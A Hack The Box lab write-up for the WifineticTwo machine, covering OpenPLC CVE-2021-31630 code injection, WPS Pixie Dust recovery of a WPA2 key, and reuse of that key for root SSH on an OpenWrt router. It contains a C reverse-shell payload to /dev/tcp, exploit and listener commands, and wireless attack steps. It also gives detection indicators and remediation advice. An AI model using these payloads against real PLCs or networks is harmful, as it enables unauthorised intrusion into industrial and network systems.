---
slug: "hackthebox/machines/htb-wifinetictwo"
event: "hack-the-box-machines"
title: "HTB WifineticTwo Writeup"
summary: "Linux writeup covering authenticated OpenPLC RCE, WPS Pixie Dust recovery, and pivoting to an OpenWrt router for root."
date: 2026-12-04
tags:
  - htb
  - linux
  - web
  - openplc
  - wireless
  - wps
  - pivoting
  - privilege-escalation
category: "hack-the-box"
difficulty: "medium"
platform: "hackthebox"
boxImage: "/images/writeups/hackthebox/wifinetictwo/cover.webp"
draft: false
---
![WifineticTwo machine owned](/images/writeups/hackthebox/wifinetictwo/pasted-image-20261204180505.png)

# Machine Information

|Item|Value|
|---|---|
|Machine|WifineticTwo|
|Platform|Hack The Box|
|Difficulty|Medium|
|OS|Linux|
|User Flag|`[REDACTED_FLAG]`|
|Root Flag|`[REDACTED_FLAG]`|

---

# Summary

WifineticTwo is a two-stage target. A network-exposed OpenPLC Webserver v3 on TCP/8080 accepts the vendor's documented default account and permits authenticated remote code execution through a custom hardware-layer upload (CVE-2021-31630). Code execution lands in the PLC service context, which runs as `root` on this instance.

The compromised host also holds a wireless interface attached to a separate WPA2-PSK network. The upstream access point advertises WPS, and a PIN and PSK were recovered from the WSC enrollment exchange. That PSK was then accepted as the router's root SSH credential, yielding administrative control of the OpenWrt edge device.

---

# Attack Chain

```text
TCP/8080 OpenPLC Webserver v3
        |
Default Credentials
        |
CVE-2021-31630 (Custom Layer Code Injection)
        |
root on attica01
        |
wlan0 -> plcrouter (WPA2-PSK, WPS enabled)
        |
WPS Pixie Dust / PIN Recovery
        |
WPA2 PSK Recovery
        |
PSK Reuse as Router Root Credential
        |
root on OpenWrt 23.05.2
```

---

# Recon

## Nmap

```bash
nmap -sC -sV -p- --min-rate 5000 [REDACTED_TARGET_IP]
```

Discovered services:

```text
22/tcp    open  ssh   OpenSSH 8.2p1 Ubuntu
8080/tcp  open  http  Werkzeug/1.0.1 Python/2.7.18
```

The `Werkzeug/1.0.1 Python/2.7.18` banner is a strong indicator of the legacy OpenPLC v3 stack.

## Application Fingerprinting

```bash
curl -s -D - http://[REDACTED_TARGET_IP]:8080/ -o /dev/null
```

```text
HTTP/1.0 302 FOUND
location: http://[REDACTED_TARGET_IP]:8080/login
server: Werkzeug/1.0.1 Python/2.7.18
```

The login form is the stock OpenPLC v3 page. OpenPLC documents default credentials of `openplc` / `openplc`, and they were accepted here.

## Verifying the Authenticated Session

An HTTP `200` or `302` from `/login` alone does not prove authentication, and matching the string `plc` in the HTML is too weak, because it appears on unauthenticated pages. Use a differential test with a negative control.

```bash
# Negative control: wrong password
curl -s -d 'username=openplc&password=wrong' \
  http://[REDACTED_TARGET_IP]:8080/login | grep -c 'Bad credentials'

# Positive: cookie jar plus protected resources
curl -c /tmp/c.txt -s -o /dev/null -d 'username=openplc&password=openplc' \
  http://[REDACTED_TARGET_IP]:8080/login
curl -b /tmp/c.txt -s -o /dev/null -w '%{http_code}\n' http://[REDACTED_TARGET_IP]:8080/dashboard
curl -b /tmp/c.txt -s -o /dev/null -w '%{http_code}\n' http://[REDACTED_TARGET_IP]:8080/hardware
```

Unauthenticated requests to `/dashboard` and `/hardware` redirect to `/login`; authenticated requests return `200` and a `session` cookie is issued. That establishes the authenticated state.

---

# Initial Access

## CVE-2021-31630

|Field|Value|
|---|---|
|CVE|CVE-2021-31630|
|CVSS 3.1|8.8 — High|
|CWE|CWE-94 (Improper Control of Generation of Code)|
|Vector|Network, authenticated|
|Public exploit|Yes|

The `/hardware` endpoint accepts a `custom_layer_code` field containing C source, writes it into the PLC build tree, and `/compile-program?file=blank_program.st` invokes the toolchain on it. The PLC runtime then executes the compiled layer, so attacker-supplied C becomes native code in the PLC service context. The correct classification is code injection (CWE-94), not OS command injection.

## Exploitation

Start the listener before running the exploit. The reverse shell connects independently of the HTTP response.

```bash
# Terminal 1
nc -lvnp 4444

# Terminal 2
python3 exploit.py -lh [REDACTED_ATTACKER_IP] -lp 4444 -u openplc -p openplc \
  http://[REDACTED_TARGET_IP]:8080/
```

Typical output:

```text
[+] Service is Online!
[+] Logged in!
[+] PLC Stopped!
[+] Cleanup successful!
[+] Payload uploaded!
[+] Compilation successful!
[!] Starting PLC...
[-] Exception : HTTPConnectionPool(...): Read timed out. (read timeout=20)
```

The `Read timed out` on `Starting PLC` is expected client-side behavior: the PLC starts server-side and the HTTP response blocks longer than the client timeout. Treat that message as inconclusive evidence. Execution is confirmed by the inbound connection on the listener, `id` returning `uid=0(root)`, and `hostname` returning `attica01`.

```text
root@attica01:/opt/PLC/OpenPLC_v3/webserver#
```

The PLC service runs as `root` on this instance, which amplifies the web vulnerability into full host compromise.

## Stabilising the Shell

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
export TERM=xterm
```

## Reference Payload Defects

Three issues in the public PoC are worth knowing about.

1. **Fork storm.** The stock payload spawns a new reverse shell on every PLC scan cycle. This pegs the CPU and makes the single-threaded Werkzeug server slow to answer `/login`. Replace `updateCustomOut()` with a one-shot version:

```c
void updateCustomOut(void)
{
    static int fired = 0;
    if (fired) return;
    fired = 1;
    system("/bin/bash -c '/bin/bash -i >& /dev/tcp/LHOST/LPORT 0>&1 &'");
}
```

2. **Login redirect hang.** The PoC follows `302 -> /dashboard`, which stalls while the PLC is under load. Post with `allow_redirects=False` and accept `302`.

3. **Timeout argument type.** The `-t` argument lacks `type=int`, so `-t 120` raises a `requests` type error. Either omit the flag or patch the parser.

## Post-Access Cleanup

Restore the PLC program so the box stops spawning shells.

```bash
curl -c /tmp/c.txt -s -o /dev/null -d 'username=openplc&password=openplc' \
  http://127.0.0.1:8080/login
curl -b /tmp/c.txt -s --max-time 5 -o /dev/null http://127.0.0.1:8080/stop_plc
curl -b /tmp/c.txt -s --max-time 5 -o /dev/null http://127.0.0.1:8080/restore_custom_hardware
```

Do not run `pkill -9 -f "/bin/bash -i"`. Your own reverse shell matches that pattern, so the command terminates the session you are typing in.

## User Flag

```bash
cat /root/user.txt
```

```text
[REDACTED_FLAG]
```

---

# Wireless Recon

The host has a wireless interface that is not part of the initial network.

```bash
iw dev
```

```text
phy#2
    Interface wlan0
        type managed
```

```bash
ip link set wlan0 up
iw dev wlan0 scan | grep -E 'BSS|SSID|WPS'
```

The scan returned a single AP:

|Field|Value|
|---|---|
|BSSID|`02:00:00:00:01:00`|
|SSID|`plcrouter`|
|Channel / freq|1 / 2412 MHz|
|Signal|-30 dBm|
|Security|WPA2-PSK, CCMP|
|WPS|Version 1.0 advertised|

The SSID is advertised in the beacon; the network is not hidden.

---

# WPS Credential Recovery

`oneshot.py` wraps `wpa_supplicant`'s WSC registrar and `pixiewps`. Pull it from the attacker host.

```bash
# Attacker
python3 -m http.server 8000

# Target
curl -o oneshot.py http://[REDACTED_ATTACKER_IP]:8000/oneshot.py
chmod +x oneshot.py
```

`oneshot.py` imports `wcwidth` for table formatting only. The minimal image has no `pip` or internet access, so a stub module was used as a temporary workaround for ASCII output. Vendor the real package for any repeatable use.

```bash
cat > wcwidth.py << 'EOF'
def wcswidth(s):
    return len(s)
EOF
```

Run the attack:

```bash
python3 oneshot.py -i wlan0 -b 02:00:00:00:01:00 -K -X -v
```

Recovered values:

|Artefact|Value|
|---|---|
|WPS PIN|`[REDACTED_PIN]`|
|WPA2 PSK|`[REDACTED_PSK]`|
|SSID|`plcrouter`|

A successful WPS recovery on its own does not prove Pixie Dust was the mechanism. The `-K` mode drives Pixie Dust, and `-X` prints the generated `pixiewps` command so the offline PIN recovery can be attributed. Keep that output alongside the WSC transcript as evidence.

Pixie Dust is an offline attack. It exploits APs whose WSC `E-S1`/`E-S2` nonces are predictable, so AP lockout controls do not help. The specific entropy defect on this AP was not independently verified.

---

# Connecting to plcrouter

```bash
cat > /tmp/plcrouter.conf <<'EOF'
network={
    ssid="plcrouter"
    psk="[REDACTED_PSK]"
}
EOF

ip link set wlan0 down
ip link set wlan0 up
pkill wpa_supplicant 2>/dev/null
wpa_supplicant -B -i wlan0 -c /tmp/plcrouter.conf
sleep 5
iw dev wlan0 link
```

```text
Connected to 02:00:00:00:01:00 (on wlan0)
        SSID: plcrouter
        freq: 2412
        signal: -30 dBm
```

## Addressing

DHCP clients were missing or hung on this image, so static addressing was used as a fallback. That carries a collision risk, so confirm the subnet is otherwise empty before assigning.

```bash
ifconfig wlan0 192.168.1.69 netmask 255.255.255.0 up
ip route
ping -c 3 192.168.1.1
```

`ip addr` automatically creates the connected route `192.168.1.0/24 dev wlan0`. That is all that is needed to reach the router.

## Routing Pitfall

Do not replace the default route. Running `ip route add default via 192.168.1.1 dev wlan0` sent the reverse shell's egress toward the wireless network instead of the attacker, and the session died.

Adding a default route does not always replace an existing one: if an identical-scope default exists the kernel returns `RTNETLINK answers: File exists`, and otherwise it installs a second default whose metric decides precedence. The exact mechanism behind the lost session was not captured in the post-mortem route table.

Safe options if a second default is genuinely required:

```bash
# Explicit, reversible precedence
ip route add default via 192.168.1.1 dev wlan0 metric 200

# Or scope to the router only
ip route add 192.168.1.1/32 dev wlan0
```

Verify before and after with `ip route get [REDACTED_ATTACKER_IP]` and `ip route show default`.

---

# Router Access

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
export TERM=xterm

ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null root@192.168.1.1
```

The recovered PSK was accepted as the root password on this instance. That is instance-specific and should not be treated as OpenWrt behavior; stock OpenWrt ships without a root password and normally refuses passwordless remote root login.

Disabling host key verification removes man-in-the-middle protection and is not standard practice. In a real engagement, obtain the router's host key fingerprint out of band and pin it in `known_hosts`.

```text
BusyBox v1.36.1 (2023-11-14 13:38:11 UTC) built-in shell (ash)

 -----------------------------------------------------
 OpenWrt 23.05.2, r23630-842932a63d
 -----------------------------------------------------
=== WARNING! =====================================
There is no root password defined on this device!
Use the "passwd" command to set up a new password
--------------------------------------------------

root@ap:~#
```

The "no root password" banner is a static login banner file and does not describe live account state. Do not treat it as evidence of passwordless root; a password was in fact required and accepted.

## Root Flag

```bash
cat /root.txt
```

```text
[REDACTED_FLAG]
```

---

# Flags

## User

```text
[REDACTED_FLAG]
```

## Root

```text
[REDACTED_FLAG]
```

---

# Detection

These are candidate indicators for a lab or production baseline. They were not operationally validated here and need tuning against normal PLC deployment activity.

|Telemetry|Signal|
|---|---|
|Web/access logs (8080)|`POST /hardware` followed by `GET /compile-program` in the same session|
|PLC build tree (FIM)|Unexpected `custom_layer_code` or `hardware_layer` changes|
|Process audit|PLC runtime spawning `sh`/`bash`, or outbound TCP to non-plant IPs|
|Network egress|PLC host initiating outbound connections to internet or VPN ranges on high ports|
|Wireless IDS|WSC M1–M7 exchange with a registrar MAC outside the provisioning allow-list|
|Router auth logs|Root SSH login from the wireless segment|
|Host integrity|New default route via a wireless gateway; `wlan0` associated with an unknown SSID|

---

# Remediation

- Replace default credentials with unique, rotated PLC accounts and add MFA at the management plane.
- Patch OpenPLC against CVE-2021-31630 and validate the fix before relying on it.
- Remove the PLC web UI from untrusted networks; place it behind an authenticated jump host or VPN.
- Run the PLC service as a dedicated unprivileged user with a restricted filesystem view.
- Disable WPS, or use a registrar allow-list and monitor WSC activity where it cannot be disabled.
- Rotate the PSK after suspected compromise, and never reuse it as an administrative credential. Set a strong unique router root password and prefer key-based admin.
- Apply egress filtering from OT hosts so a compromised PLC cannot open outbound connections.
- Treat access point management as a Tier-0 asset and monitor it.

---

# Lessons Learned

- **Evidence discipline.** A client timeout is not proof of execution. Listener records, `id`, and process lineage are.
- **Attribute carefully.** Credential recovery does not prove Pixie Dust. Keep the `pixiewps` output before naming the technique.
- **Exploit side effects mimic failure.** The forking payload's CPU load looked like a dead webserver. A one-shot payload is safer and more reliable.
- **Know your routing.** A careless default route change severed the channel used to fix it. Connected routes are usually enough for a pivot.
- **Banners lie.** The OpenWrt warning about a missing root password is a static file, not live account state.
- **Credential reuse across trust boundaries** is what turned a wireless bridge into edge-device admin.
